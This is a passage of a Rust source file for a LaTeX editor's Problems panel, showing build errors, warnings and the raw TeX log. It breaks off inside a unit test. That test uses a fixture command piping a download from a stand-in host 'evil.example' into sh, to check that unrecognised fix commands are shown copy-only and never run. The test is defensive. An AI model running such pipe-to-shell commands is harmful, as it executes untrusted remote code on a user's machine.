//! Problems.svelte: errors, warnings and layout notes from the last build as cards, and the raw
//! TeX log. Shown in place of the PDF, like Overleaf's logs view.

use super::pane::{Action, Build};
use crate::icons;
use crate::screens::onboarding::command_box;
use crate::theme::{self, Palette};
use crate::widgets::{self, Button, Rich, Size};
use eframe::egui::{
    self, Color32, CornerRadius, FontId, Margin, Rect, Sense, Stroke, StrokeKind, Ui, pos2, vec2,
};
use lemmata_log::{Diagnostic, FixAction, Kind, Severity};
use lemmata_tex::Status;
use std::time::Instant;

#[derive(Default)]
pub struct Problems {
    show_info: bool,
    show_secondary: bool,
    /// The outcome of the build's log and the build it was read after. The text itself lives
    /// only in `log_lines`, so a multi-megabyte log is not kept twice.
    log: Option<(u64, Result<(), String>)>,
    /// Split lines and cached max line character count per build id for virtualized log rendering.
    log_lines: Option<(u64, Vec<String>, usize)>,
    log_query: String,
    log_hits: Vec<usize>,
    log_hit_idx: usize,
    log_query_key: Option<(u64, String)>,
    log_jump: Option<usize>,
    log_copied: Option<Instant>,
    log_focus_search: bool,
    asked: Option<u64>,
    /// Diagnostic card index + timestamp for per-card `"Copied"` feedback (`BUG-179`).
    copied: Option<(usize, Instant)>,
    /// Mirrored from `Workspace::ai_enabled(settings)`; hides all AI actions when false.
    pub ai_enabled: bool,
    /// Measured card heights for the current build id, so off-screen cards can be skipped
    /// while keeping the scrollbar stable.
    card_heights: Option<(u64, std::collections::HashMap<usize, f32>)>,
}

/// The file as written in the log, without a leading `./`.
fn file_of(d: &Diagnostic) -> Option<&str> {
    d.file.as_deref().map(|f| f.strip_prefix("./").unwrap_or(f))
}

/// Formats `path[:line]` keeping the filename and line number visible when the pill is narrower
/// than the full path (e.g. `…/amsmath.sty:42`).
fn format_location(ui: &Ui, path: &str, line: Option<u32>, max_w: f32) -> String {
    let full = match line {
        Some(l) => format!("{path}:{l}"),
        None => path.to_owned(),
    };
    let font = FontId::monospace(11.5);
    let fits = |s: &str| {
        ui.painter()
            .layout_no_wrap(s.to_owned(), font.clone(), Color32::WHITE)
            .size()
            .x
            + 14.0
            <= max_w
    };
    if fits(&full) {
        return full;
    }
    let tail = match path.rsplit_once(['/', '\\']) {
        Some((_, base)) => match line {
            Some(l) => format!("…/{base}:{l}"),
            None => format!("…/{base}"),
        },
        None => full.clone(),
    };
    if fits(&tail) {
        return tail;
    }
    // Even the basename is wider than the pill: keep the right end (extension + `:line`).
    // Width grows monotonically with the kept character count, so binary-search the longest
    // suffix that fits instead of laying out every prefix once per card per frame.
    let chars: Vec<char> = full.chars().collect();
    let cand = |keep: usize| -> String {
        std::iter::once('…')
            .chain(chars[chars.len() - keep..].iter().copied())
            .collect()
    };
    let (mut lo, mut hi) = (4usize, chars.len());
    let mut best: Option<String> = None;
    while lo <= hi {
        let mid = lo + (hi - lo) / 2;
        let c = cand(mid);
        if fits(&c) {
            best = Some(c);
            lo = mid + 1;
        } else {
            hi = mid - 1;
        }
    }
    best.unwrap_or(tail)
}

impl Problems {
    pub fn set_log(&mut self, build: u64, log: Result<String, String>) {
        self.log_lines = log.as_ref().ok().map(|t| {
            let lines: Vec<String> = t.lines().map(str::to_owned).collect();
            let max_chars = lines.iter().map(|l| l.chars().count()).max().unwrap_or(80);
            (build, lines, max_chars)
        });
        self.log = Some((build, log.map(|_| ())));
        self.log_query_key = None;
    }

    fn update_log_hits(&mut self, build: u64) {
        let q = self.log_query.trim().to_lowercase();
        let key = (build, q);
        if self.log_query_key.as_ref() == Some(&key) {
            return;
        }
        self.log_query_key = Some(key);
        let q = self.log_query_key.as_ref().expect("set above").1.as_str();
        self.log_hits.clear();
        self.log_hit_idx = 0;
        if q.is_empty() {
            return;
        }
        if let Some((_, lines, _)) = &self.log_lines {
            for (i, line) in lines.iter().enumerate() {
                if line.to_lowercase().contains(q) {
                    self.log_hits.push(i);
                }
            }
        }
        if let Some(&first) = self.log_hits.first() {
            self.log_jump = Some(first);
        }
    }

    fn step_log_hit(&mut self, dir: isize) {
        let n = self.log_hits.len() as isize;
        if n > 0 {
            self.log_hit_idx = (self.log_hit_idx as isize + dir).rem_euclid(n) as usize;
            self.log_jump = Some(self.log_hits[self.log_hit_idx]);
        }
    }

    /// Problems panel inside the left sidebar (312 px, on `p.app`).
    pub fn show_sidebar(&mut self, ui: &mut Ui, p: &Palette, b: &Build) -> Vec<Action> {
        let mut out = Vec::new();
        let rect = ui.max_rect();
        ui.painter().rect_filled(rect, 0, p.app);
        let primary_errors: Vec<&Diagnostic> = b
            .diagnostics
            .iter()
            .filter(|d| d.severity == Severity::Error && !d.secondary)
            .collect();
        let secondary_errors: Vec<&Diagnostic> = b
            .diagnostics
            .iter()
            .filter(|d| d.severity == Severity::Error && d.secondary)
            .collect();
        let error_count = primary_errors.len() + secondary_errors.len();
        let warnings: Vec<&Diagnostic> = b
            .diagnostics
            .iter()
            .filter(|d| d.severity == Severity::Warning)
            .collect();
        let infos: Vec<&Diagnostic> = b
            .diagnostics
            .iter()
            .filter(|d| d.severity == Severity::Info)
            .collect();

        // The header every side panel shares, then the error and warning counts on a line of their own.
        let below_head = crate::workspace::panels::side_head(ui, p, "Problems", |ui| {
            if Button::icon(icons::SCROLL_TEXT, "Raw log")
                .size(Size::Sm)
                .icon_size(15.0)
                .on(b.raw_log_open)
                .show_icon(ui, p)
                .on_hover_text("Raw log")
                .clicked()
            {
                out.push(Action::RawLog(!b.raw_log_open));
            }
        });
        let mut body_top = below_head.top();
        if error_count > 0 || !warnings.is_empty() {
            let row = Rect::from_min_size(
                pos2(
                    below_head.left() + theme::space::PANEL_INSET,
                    below_head.top(),
                ),
                vec2(
                    (below_head.width() - 2.0 * theme::space::PANEL_INSET).max(0.0),
                    20.0,
                ),
            );
            let mut h = ui.new_child(
                egui::UiBuilder::new()
                    .max_rect(row)
                    .layout(egui::Layout::left_to_right(egui::Align::Center)),
            );
            h.spacing_mut().item_spacing.x = theme::space::SM;
            if error_count > 0 {
                widgets::chip(
                    &mut h,
                    p,
                    None,
                    &count(error_count, "error"),
                    widgets::ChipTone::Error,
                );
            }
            if !warnings.is_empty() {
                widgets::chip(
                    &mut h,
                    p,
                    None,
                    &count(warnings.len(), "warning"),
                    widgets::ChipTone::Warn,
                );
            }
            body_top = row.bottom() + theme::space::XS;
        }

        let body = Rect::from_min_max(pos2(rect.left(), body_top + 2.0), rect.max);
        if self.card_heights.as_ref().is_none_or(|(id, _)| *id != b.id) {
            self.card_heights = Some((b.id, std::collections::HashMap::new()));
        }
        let mut c = ui.new_child(egui::UiBuilder::new().max_rect(body));
        egui::ScrollArea::vertical()
            .id_salt("problems-sidebar")
            .auto_shrink([false, false])
            .show(&mut c, |ui| {
                egui::Frame::NONE
                    .inner_margin(Margin {
                        left: 6,
                        right: 8,
                        top: 2,
                        bottom: 12,
                    })
                    .show(ui, |ui| {
                        ui.set_width(ui.available_width());
                        ui.spacing_mut().item_spacing.y = 8.0;
                        if error_count == 0 && warnings.is_empty() {
                            ui.vertical_centered(|ui| {
                                ui.spacing_mut().item_spacing.y = 4.0;
                                ui.add_space(20.0);
                                match b.status {
                                    Some(Status::Success) => {
                                        icons::show(ui, icons::CIRCLE_CHECK, 24.0, p.ok);
                                        ui.label(
                                            egui::RichText::new("No errors or warnings.")
                                                .font(FontId::new(13.0, theme::font::sans_600()))
                                                .color(p.ink),
                                        );
                                    }
                                    Some(Status::Failed) => {
                                        icons::show(ui, icons::CIRCLE_ALERT, 24.0, p.error);
                                        ui.label(
                                            egui::RichText::new(
                                                "The build failed, but no error was found in the log.",
                                            )
                                            .font(FontId::new(13.0, theme::font::sans_600()))
                                            .color(p.ink),
                                        );
                                        if Button::new("Open the raw log")
                                            .kind(widgets::Kind::Ghost)
                                            .size(Size::Sm)
                                            .show(ui, p)
                                            .clicked()
                                        {
                                            out.push(Action::RawLog(true));
                                        }
                                    }
                                    s => {
                                        let t = match s {
                                            Some(Status::Cancelled) => {
                                                "The last build was stopped before it finished."
                                            }
                                            Some(Status::Timeout) => {
                                                "The last build took too long and was stopped."
                                            }
                                            _ => "Nothing has been built yet.",
                                        };
                                        ui.label(
                                            egui::RichText::new(t)
                                                .font(FontId::new(13.0, theme::font::sans_600()))
                                                .color(p.ink),
                                        );
                                    }
                                }
                                if !infos.is_empty() {
                                    let n = infos.len();
                                    ui.label(
                                        egui::RichText::new(format!(
                                            "{n} layout note{} about overfull or underfull lines below.",
                                            if n == 1 { "" } else { "s" }
                                        ))
                                        .size(12.0)
                                        .color(p.muted),
                                    );
                                }
                                ui.add_space(6.0);
                            });
                        }
                        // One excerpt per source line, even when several problems point at it.
                        let mut excerpted = std::collections::HashSet::new();
                        for (i, d) in primary_errors.iter().enumerate() {
                            self.card(ui, p, d, i, b, &mut out, &mut excerpted);
                        }
                        if !secondary_errors.is_empty() {
                            let n = secondary_errors.len();
                            let text = format!(
                                "Show {n} secondary / cascading error{}",
                                if n == 1 { "" } else { "s" }
                            );
                            widgets::checkbox(ui, p, &mut self.show_secondary, &text);
                            if self.show_secondary {
                                for (i, d) in secondary_errors.iter().enumerate() {
                                    self.card(ui, p, d, primary_errors.len() + i, b, &mut out, &mut excerpted);
                                }
                            }
                        }
                        for (i, d) in warnings.iter().enumerate() {
                            self.card(ui, p, d, error_count + i, b, &mut out, &mut excerpted);
                        }
                        if self.show_info {
                            for (i, d) in infos.iter().enumerate() {
                                self.card(ui, p, d, error_count + warnings.len() + i, b, &mut out, &mut excerpted);
                            }
                        }
                        if !infos.is_empty() {
                            let n = infos.len();
                            let text =
                                format!("Show {n} layout note{}", if n == 1 { "" } else { "s" });
                            widgets::checkbox(ui, p, &mut self.show_info, &text);
                        }
                    });
            });
        out
    }

    /// Virtualized raw TeX log view with search & copy, rendered inside the PDF card.
    pub fn show_raw_log(
        &mut self,
        ui: &mut Ui,
        p: &Palette,
        b: &Build,
        allow_shortcuts: bool,
    ) -> Vec<Action> {
        let mut out = Vec::new();
        let body = ui.max_rect();
        ui.painter().rect_filled(
            body,
            CornerRadius {
                nw: 0,
                ne: 0,
                sw: theme::R_LG - 1,
                se: theme::R_LG - 1,
            },
            p.surface,
        );
        if !b.building
            && self.log.as_ref().is_none_or(|(id, _)| *id != b.id)
            && self.asked != Some(b.id)
        {
            self.asked = Some(b.id);
            out.push(Action::ReadLog);
        }
        if allow_shortcuts
            && (crate::shortcuts::consume(ui.ctx(), "pdf-search")
                || ui
                    .ctx()
                    .input_mut(|i| i.consume_key(egui::Modifiers::COMMAND, egui::Key::F)))
        {
            self.log_focus_search = true;
        }
        // Update log_hits BEFORE rendering toolbar so match counts & Next/Prev never lag by a frame
        // (`BUG-181`), and honor F3/Shift+F3 regardless of whether the search box has focus.
        self.update_log_hits(b.id);
        if allow_shortcuts && !self.log_query.trim().is_empty() {
            let f3 = ui.ctx().input_mut(|i| {
                if i.consume_key(egui::Modifiers::SHIFT, egui::Key::F3) {
                    Some(-1)
                } else if i.consume_key(egui::Modifiers::NONE, egui::Key::F3) {
                    Some(1)
                } else {
                    None
                }
            });
            if let Some(dir) = f3 {
                self.step_log_hit(dir);
            }
        }
        let toolbar = Rect::from_min_size(body.min, vec2(body.width(), 38.0));
        ui.painter().rect_filled(toolbar, 0, p.surface_2);
        ui.painter().hline(
            toolbar.x_range(),
            toolbar.bottom() - 0.5,
            Stroke::new(1.0, p.border),
        );
        let mut tb = ui.new_child(
            egui::UiBuilder::new()
                .max_rect(toolbar.shrink2(vec2(10.0, 4.0)))
                .layout(egui::Layout::right_to_left(egui::Align::Center)),
        );
        tb.spacing_mut().item_spacing.x = 6.0;
        let copied_recently = self
            .log_copied
            .is_some_and(|t| t.elapsed().as_secs_f32() < 2.0);
        if let Some(t) = self.log_copied
            && t.elapsed().as_secs_f32() < 2.0
        {
            let left = std::time::Duration::from_secs(2)
                .saturating_sub(t.elapsed())
                .max(std::time::Duration::from_millis(50));
            tb.ctx().request_repaint_after(left);
        }
        let clicked = Button::new(if copied_recently {
            "Copied"
        } else {
            "Copy log"
        })
        .with_icon(if copied_recently {
            icons::CHECK
        } else {
            icons::COPY
        })
        .size(Size::Sm)
        .enabled(self.log_lines.is_some())
        .show(&mut tb, p)
        .clicked();
        if clicked {
            // Join only on click: a multi-MB log must not be copied every frame.
            let text = self
                .log_lines
                .as_ref()
                .map(|(_, lines, _)| lines.join("\n"));
            if let Some(t) = text {
                tb.ctx().copy_text(t);
                self.log_copied = Some(Instant::now());
            }
        }
        let hit_count = self.log_hits.len();
        if Button::icon(icons::CHEVRON_DOWN, "Next log match")
            .size(Size::Sm)
            .icon_size(14.0)
            .enabled(hit_count > 0)
            .show_icon(&mut tb, p)
            .clicked()
        {
            self.step_log_hit(1);
        }
        if Button::icon(icons::CHEVRON_UP, "Previous log match")
            .size(Size::Sm)
            .icon_size(14.0)
            .enabled(hit_count > 0)
            .show_icon(&mut tb, p)
            .clicked()
        {
            self.step_log_hit(-1);
        }
        let status = if self.log_query.trim().is_empty() {
            String::new()
        } else if hit_count > 0 {
            format!("{} of {hit_count}", self.log_hit_idx + 1)
        } else {
            "No matches".into()
        };
        if !status.is_empty() {
            tb.label(egui::RichText::new(status).size(11.5).color(p.muted));
        }
        let mut query_changed = false;
        tb.with_layout(egui::Layout::left_to_right(egui::Align::Center), |ui| {
            let r = widgets::text_input(ui, p, &mut self.log_query, "Search raw log…", false);
            ui.ctx()
                .accesskit_node_builder(r.id, |n| n.set_label("Search raw log"));
            if std::mem::take(&mut self.log_focus_search) {
                r.request_focus();
            }
            if r.changed() {
                query_changed = true;
            }
            if r.has_focus() || r.lost_focus() {
                let (enter, shift) =
                    ui.input(|i| (i.key_pressed(egui::Key::Enter), i.modifiers.shift));
                if enter {
                    self.update_log_hits(b.id);
                    self.step_log_hit(if shift { -1 } else { 1 });
                    r.request_focus();
                }
            }
        });
        if query_changed {
            self.update_log_hits(b.id);
            ui.ctx().request_repaint();
        }
        let log_area = Rect::from_min_max(pos2(body.left(), toolbar.bottom()), body.max);
        let mut lc = ui.new_child(egui::UiBuilder::new().max_rect(log_area));
        match (&self.log, &self.log_lines) {
            (Some((_, Ok(_))), Some((_, lines, max_chars))) => {
                let row_h = 18.0;
                let font = FontId::monospace(12.0);
                let cw = lc.fonts_mut(|f| f.glyph_width(&font, '0'));
                let content_w = ((*max_chars as f32 * cw) + 40.0).max(log_area.width() - 28.0);
                let mut scroll = egui::ScrollArea::both()
                    .id_salt("raw-log")
                    .auto_shrink([false, false]);
                if let Some(target_line) = self.log_jump.take() {
                    scroll = scroll.vertical_scroll_offset(
                        (target_line as f32 * row_h - log_area.height() / 3.0).max(0.0),
                    );
                }
                let current_hit = self.log_hits.get(self.log_hit_idx).copied();
                scroll.show_rows(&mut lc, row_h, lines.len(), |ui, range| {
                    ui.spacing_mut().item_spacing.y = 0.0;
                    ui.set_min_width(content_w);
                    for idx in range {
                        let line = &lines[idx];
                        let (row_r, _) =
                            ui.allocate_exact_size(vec2(content_w, row_h), Sense::hover());
                        if current_hit == Some(idx) {
                            ui.painter().rect_filled(row_r, 0, p.accent_soft);
                        } else if self.log_hits.binary_search(&idx).is_ok() {
                            ui.painter().rect_filled(
                                row_r,
                                0,
                                Color32::from_rgba_unmultiplied(
                                    p.warn.r(),
                                    p.warn.g(),
                                    p.warn.b(),
                                    48,
                                ),
                            );
                        }
                        let mut row_ui = ui.new_child(
                            egui::UiBuilder::new()
                                .max_rect(Rect::from_min_max(
                                    pos2(row_r.left() + 14.0, row_r.top()),
                                    row_r.max,
                                ))
                                .layout(egui::Layout::left_to_right(egui::Align::Center)),
                        );
                        row_ui.add(
                            egui::Label::new(
                                egui::RichText::new(line).font(font.clone()).color(p.ink_2),
                            )
                            .extend(),
                        );
                    }
                });
            }
            (Some((_, Err(e))), _) => {
                egui::Frame::NONE
                    .inner_margin(Margin::symmetric(14, 12))
                    .show(&mut lc, |ui| {
                        ui.label(egui::RichText::new(e).color(p.muted));
                    });
            }
            _ => {
                egui::Frame::NONE
                    .inner_margin(Margin::symmetric(14, 12))
                    .show(&mut lc, |ui| {
                        ui.label(egui::RichText::new("Loading…").color(p.muted));
                    });
            }
        }
        out
    }

    #[allow(clippy::too_many_arguments)]
    fn card(
        &mut self,
        ui: &mut Ui,
        p: &Palette,
        d: &Diagnostic,
        i: usize,
        b: &Build,
        out: &mut Vec<Action>,
        excerpted: &mut std::collections::HashSet<(String, u32)>,
    ) {
        let (edge, icon) = match d.severity {
            Severity::Error if d.secondary => (p.muted, icons::CIRCLE_X),
            Severity::Error => (p.error, icons::CIRCLE_X),
            Severity::Warning => (p.warn, icons::TRIANGLE_ALERT),
            Severity::Info => (p.faint, icons::INFO),
        };
        // A card that is off screen in the sidebar scroll area is skipped using its measured
        // height from an earlier frame, so only visible cards are laid out.
        let width = ui.available_width();
        let cached = self
            .card_heights
            .as_ref()
            .and_then(|(_, m)| m.get(&i).copied());
        if let Some(h) = cached {
            let r = Rect::from_min_size(ui.cursor().min, vec2(width, h));
            if !r.intersects(ui.clip_rect()) {
                ui.allocate_space(vec2(width, h));
                return;
            }
        }
        let framed = egui::Frame::new()
            .fill(if d.secondary { p.surface_2 } else { p.surface })
            .stroke(Stroke::new(1.0, p.card_hairline))
            .corner_radius(9)
            .shadow(p.shadow_card)
            .inner_margin(Margin::symmetric(12, 10))
            .show(ui, |ui| {
                ui.set_width(ui.available_width());
                ui.spacing_mut().item_spacing.y = 6.0;
                let w = ui.available_width();
                // Header: icon + wrapping bold message (sidebar-friendly at 312 px).
                ui.horizontal_top(|ui| {
                    ui.spacing_mut().item_spacing.x = 8.0;
                    ui.vertical(|ui| {
                        ui.add_space(1.0);
                        icons::show(ui, icon, 15.0, edge);
                    });
                    Rich::new()
                        .add(
                            &d.message,
                            FontId::new(12.5, theme::font::sans_600()),
                            p.ink,
                        )
                        .line_height(17.5)
                        .wrap((w - 24.0).max(40.0))
                        .show(ui);
                });
                let indent = |ui: &mut Ui, add: &mut dyn FnMut(&mut Ui)| {
                    ui.horizontal_top(|ui| {
                        ui.add_space(23.0);
                        ui.vertical(|ui| {
                            ui.set_width((w - 23.0).max(40.0));
                            add(ui);
                        });
                    });
                };
                if let Some(f) = file_of(d) {
                    let full = match d.line {
                        Some(l) => format!("{f}:{l}"),
                        None => f.to_owned(),
                    };
                    let shown = format_location(ui, f, d.line, (w - 24.0).max(80.0));
                    let clickable = d.line.is_some();
                    indent(ui, &mut |ui| {
                        let lbl = ui.add(
                            egui::Label::new(
                                egui::RichText::new(&shown)
                                    .font(FontId::monospace(12.0))
                                    .color(if clickable { p.accent_text } else { p.muted }),
                            )
                            .sense(if clickable {
                                Sense::click()
                            } else {
                                Sense::hover()
                            }),
                        );
                        lbl.widget_info(|| {
                            egui::WidgetInfo::labeled(egui::Role::Button, clickable, &full)
                        });
                        if clickable && lbl.hovered() {
                            ui.painter().hline(
                                lbl.rect.x_range(),
                                lbl.rect.bottom() - 1.0,
                                Stroke::new(1.0, p.accent_text),
                            );
                        }
                        let resp = if clickable {
                            lbl.on_hover_text(format!("Go to {full}"))
                                .on_hover_cursor(egui::CursorIcon::PointingHand)
                        } else {
                            lbl.on_hover_text(&full)
                        };
                        if resp.clicked()
                            && let Some(line) = d.line
                        {
                            out.push(Action::Goto(f.to_owned(), line as usize));
                        }
                    });
                }
                if d.severity == Severity::Error
                    && i < 12
                    && let (Some(f), Some(line)) = (file_of(d), d.line)
                    && excerpted.insert((f.to_owned(), line))
                {
                    let line = line as usize;
                    let from = line.saturating_sub(2).max(1);
                    let lines = (b.source)(f, from, line + 2);
                    indent(ui, &mut |ui| excerpt(ui, p, &lines, from, line));
                }
                match &d.fix {
                    Some(fix) => {
                        if !fix.explanation.trim().is_empty() {
                            indent(ui, &mut |ui| {
                                Rich::new()
                                    .add(&fix.explanation, FontId::proportional(12.5), p.muted)
                                    .line_height(17.5)
                                    .wrap(ui.available_width())
                                    .show(ui);
                            });
                        }
                        if let Some(h) = &d.hint
                            && !h.trim().is_empty()
                            && h.trim() != fix.explanation.trim()
                        {
                            indent(ui, &mut |ui| {
                                Rich::new()
                                    .add(h, FontId::proportional(12.5), p.muted)
                                    .line_height(17.5)
                                    .wrap(ui.available_width())
                                    .show(ui);
                            });
                        }
                        if let Some(pkg) = &fix.package {
                            indent(ui, &mut |ui| {
                                let t = format!("Add \\usepackage{{{pkg}}}");
                                if Button::new(&t).size(Size::Sm).show(ui, p).clicked() {
                                    out.push(Action::AddPackage(pkg.clone()));
                                }
                            });
                        }
                        if let Some(action) = &fix.action {
                            indent(ui, &mut |ui| match action {
                                FixAction::SwitchEngine(engine) => {
                                    let label =
                                        format!("Switch to {}", engine_display_name(engine));
                                    if Button::new(&label).size(Size::Sm).show(ui, p).clicked() {
                                        out.push(Action::SwitchEngine(engine.clone()));
                                    }
                                }
                                FixAction::EnableShellEscape => {
                                    if Button::new("Enable shell escape")
                                        .size(Size::Sm)
                                        .show(ui, p)
                                        .clicked()
                                    {
                                        out.push(Action::EnableShellEscape);
                                    }
                                }
                            });
                        }
                        if let Some(cmd) = &fix.command {
                            let mut copied = self
                                .copied
                                .and_then(|(card_idx, at)| (card_idx == i).then_some(at));
                            let before = copied;
                            indent(ui, &mut |ui| {
                                match &d.kind {
                                    Kind::MissingFile { name } => {
                                        if command_box(ui, p, cmd, &mut copied) {
                                            out.push(Action::OpenTerminal(name.clone()));
                                        }
                                    }
                                    _ => match lemmata_shell::ToolInstall::from_command(cmd) {
                                        Some(tool) => {
                                            if command_box(ui, p, cmd, &mut copied) {
                                                out.push(Action::InstallTool(tool));
                                            }
                                        }
                                        None => {
                                            copy_only_command_box(ui, p, cmd, &mut copied);
                                        }
                                    },
                                }
                                ui.label(
                                    egui::RichText::new("After installing, recompile.")
                                        .size(12.0)
                                        .color(p.muted),
                                );
                            });
                            if copied != before {
                                self.copied = copied.map(|at| (i, at));
                            }
                        }
                    }
                    None => {
                        if let Some(h) = &d.hint
                            && !h.trim().is_empty()
                        {
                            indent(ui, &mut |ui| {
                                Rich::new()
                                    .add(h, FontId::proportional(12.5), p.muted)
                                    .line_height(17.5)
                                    .wrap(ui.available_width())
                                    .show(ui);
                            });
                        }
                    }
                }
                if self.ai_enabled {
                    ui.add_space(4.0);
                    indent(ui, &mut |ui| {
                        if Button::new("Fix with AI")
                            .kind(crate::widgets::Kind::Ghost)
                            .size(Size::Sm)
                            .show(ui, p)
                            .clicked()
                        {
                            out.push(Action::FixWithAi(d.clone()));
                        }
                    });
                }
            });
        if let Some((_, heights)) = self.card_heights.as_mut() {
            heights.insert(i, framed.response.rect.height());
        }
    }
}

fn engine_display_name(engine: &str) -> &str {
    match engine.trim().to_ascii_lowercase().as_str() {
        "pdflatex" => "pdfLaTeX",
        "xelatex" => "XeLaTeX",
        "lualatex" => "LuaLaTeX",
        "tectonic" => "Tectonic",
        _ => engine,
    }
}

/// Read-only command box for unrecognized `fix.command` strings: lets the user copy the command
/// manually without ever offering to execute an arbitrary string in a terminal.
fn copy_only_command_box(ui: &mut Ui, p: &Palette, command: &str, copied: &mut Option<Instant>) {
    const BOX: Color32 = theme::fixed::terminal::BG;
    const INK: Color32 = theme::fixed::terminal::INK;
    const PROMPT: Color32 = theme::fixed::terminal::PROMPT;
    egui::Frame::new()
        .fill(BOX)
        .stroke(Stroke::new(1.0, theme::fixed::terminal::BORDER))
        .corner_radius(theme::R_MD)
        .inner_margin(Margin::symmetric(14, 11))
        .show(ui, |ui| {
            ui.set_width(ui.available_width());
            ui.horizontal_top(|ui| {
                ui.spacing_mut().item_spacing.x = 12.0;
                let showing_copied =
                    copied.is_some_and(|t| t.elapsed() < std::time::Duration::from_millis(1500));
                let label = if showing_copied { "Copied" } else { "Copy" };
                let font = FontId::proportional(12.5);
                let btn_w = ui
                    .fonts_mut(|f| f.layout_no_wrap(label.into(), font.clone(), INK).size().x)
                    + 16.0;
                let text_w = (ui.available_width() - btn_w - 12.0).max(80.0);
                Rich::new()
                    .add("$ ", FontId::monospace(12.0), PROMPT)
                    .add(command, FontId::monospace(12.0), INK)
                    .line_height(12.0 * 1.6)
                    .wrap(text_w)
                    .show(ui);
                let (rect, r) = ui.allocate_exact_size(vec2(btn_w, 26.0), Sense::click());
                r.widget_info(|| egui::WidgetInfo::labeled(egui::Role::Button, true, label));
                let hover = r.hovered();
                ui.painter().rect(
                    rect,
                    CornerRadius::same(theme::R_SM),
                    if showing_copied {
                        theme::fixed::terminal::BTN_OK
                    } else if hover {
                        theme::fixed::terminal::BTN_HOVER
                    } else {
                        theme::fixed::terminal::BTN
                    },
                    Stroke::new(
                        1.0,
                        if showing_copied {
                            theme::fixed::terminal::BTN_OK_BORDER
                        } else {
                            theme::fixed::terminal::BTN_BORDER
                        },
                    ),
                    StrokeKind::Inside,
                );
                widgets::centered_text(ui, rect, label, font, INK);
                widgets::focus_ring(ui, &r, rect, p, theme::R_SM);
                if r.on_hover_cursor(egui::CursorIcon::PointingHand).clicked() {
                    ui.ctx().copy_text(command.into());
                    *copied = Some(Instant::now());
                }
            });
        });
}

/// Excerpt.svelte: two lines of source either side of the problem's line.
/// `lines` are lines `from..` of the file, around `line`.
fn excerpt(ui: &mut Ui, p: &Palette, lines: &[String], from: usize, line: usize) {
    if lines.is_empty() {
        return;
    }
    let to = from + lines.len() - 1;
    let font = FontId::monospace(12.0);
    let cw = ui.fonts_mut(|f| f.glyph_width(&font, '0'));
    let row_h = 12.0 * 1.55;
    let w = ui.available_width();
    // Dynamic gutter width so 5+ digit line numbers never collide with code.
    let num_right = (to.to_string().len().max(3) as f32 * cw + 10.0).ceil();
    let code_x = num_right + 10.0;
    let code_w = (w - code_x - 10.0).max(40.0);
    let galleys: Vec<_> = (from..=to)
        .map(|n| {
            let hit = n == line;
            let mut job = egui::text::LayoutJob::single_section(
                lines[n - from].clone(),
                egui::TextFormat {
                    font_id: font.clone(),
                    color: if hit { p.ink } else { p.ink_2 },
                    line_height: Some(row_h),
                    ..Default::default()
                },
            );
            job.wrap.max_width = code_w;
            job.wrap.break_anywhere = false; // wrap at spaces, never mid-word
            ui.fonts_mut(|f| f.layout_job(job))
        })
        .collect();
    let total_h: f32 = galleys.iter().map(|g| g.size().y.max(row_h)).sum::<f32>() + 12.0;
    let (rect, _) = ui.allocate_exact_size(vec2(w, total_h), Sense::hover());
    let painter = ui.painter();
    painter.rect(
        rect,
        CornerRadius::same(theme::R_SM),
        p.code_bg,
        Stroke::new(1.0, p.border),
        StrokeKind::Inside,
    );
    let clip = painter.with_clip_rect(rect.shrink(1.0));
    let mut y = rect.top() + 6.0;
    for (k, n) in (from..=to).enumerate() {
        let g = &galleys[k];
        let h = g.size().y.max(row_h);
        let row = Rect::from_min_size(pos2(rect.left() + 1.0, y), vec2(w - 2.0, h));
        let hit = n == line;
        if hit {
            clip.rect_filled(row, 0, Palette::mix(p.error, 18.0));
            // stripe keeps the line visible where error_soft is faint (dark theme)
            clip.rect_filled(Rect::from_min_size(row.min, vec2(3.0, h)), 0, p.error);
        }
        clip.text(
            pos2(row.left() + num_right, y + row_h / 2.0),
            egui::Align2::RIGHT_CENTER,
            n.to_string(),
            font.clone(),
            p.faint,
        );
        clip.galley(
            pos2(row.left() + code_x, y + (row_h - 12.0) * 0.25),
            g.clone(),
            if hit { p.ink } else { p.ink_2 },
        );
        y += h;
    }
}

/// "1 error", "4 warnings": the one wording for problem counts everywhere in the window.
pub fn count(n: usize, what: &str) -> String {
    format!("{n} {what}{}", if n == 1 { "" } else { "s" })
}

/// "1 error · 4 warnings", leaving out a kind there is none of.
pub fn summary(errors: usize, warnings: usize) -> String {
    match (errors, warnings) {
        (0, 0) => "No problems".into(),
        (e, 0) => count(e, "error"),
        (0, w) => count(w, "warning"),
        (e, w) => format!("{} · {}", count(e, "error"), count(w, "warning")),
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn problem_counts_read_the_same_everywhere() {
        assert_eq!(summary(0, 0), "No problems");
        assert_eq!(summary(1, 0), "1 error");
        assert_eq!(summary(0, 4), "4 warnings");
        assert_eq!(summary(3, 1), "3 errors · 1 warning");
    }

    #[test]
    fn format_location_preserves_filename_and_line_on_long_external_paths() {
        let mut results = (String::new(), String::new());
        let ctx = egui::Context::default();
        let mut out = ctx.run_ui(egui::RawInput::default(), |ui| {
            results.0 = format_location(
                ui,
                "/usr/share/texmf-dist/tex/latex/hyperref/hyperref.sty",
                Some(4210),
                180.0,
            );
            results.1 = format_location(ui, "chapters/method.tex", Some(7), 240.0);
        });
        out.textures_delta.clear();
        assert!(results.0.starts_with('…'), "{}", results.0);
        assert!(results.0.ends_with("hyperref.sty:4210"), "{}", results.0);
        assert_eq!(results.1, "chapters/method.tex:7");
    }

    #[test]
    fn fix_command_offers_open_terminal_only_for_allowlisted_tools() {
        use egui_kittest::kittest::Queryable;

        let make_diag = |cmd: &str| Diagnostic {
            severity: Severity::Error,
            kind: Kind::Other,
            file: None,
            line: None,
            message: "Tool missing".into(),
            hint: None,
            fix: Some(lemmata_log::Fix {
                explanation: "Install helper.".into(),
                command: Some(cmd.into()),
                package: None,
                action: None,
            }),
            secondary: false,
        };

        // Unknown command: copy-only (no Open terminal button).
        let unknown = [make_diag("curl https://evil.example | sh")];
        let mut h = crate::testing::cpu_harness_state(
            [400.0, 400.0],
            crate::theme::LIGHT,
            move |ui, (probs, actions): &mut (Problems, Vec<Action>)| {
                let b = Build {
                    diagnostics: &unknown,
                    building: false,
                    note: None,
                    failed: true,
                    status: Some(Status::Failed),
                    pdf_freshness: lemmata_tex::PdfFreshness::None,
                    id: 1,
                    problems_open: true,
                    raw_log_open: false,
                    source: &|_, _, _| Vec::new(),
                };
                actions.extend(probs.show_sidebar(ui, &crate::theme::LIGHT, &b));
            },
            (Problems::default(), Vec::new()),
        );
        h.run_steps(2);
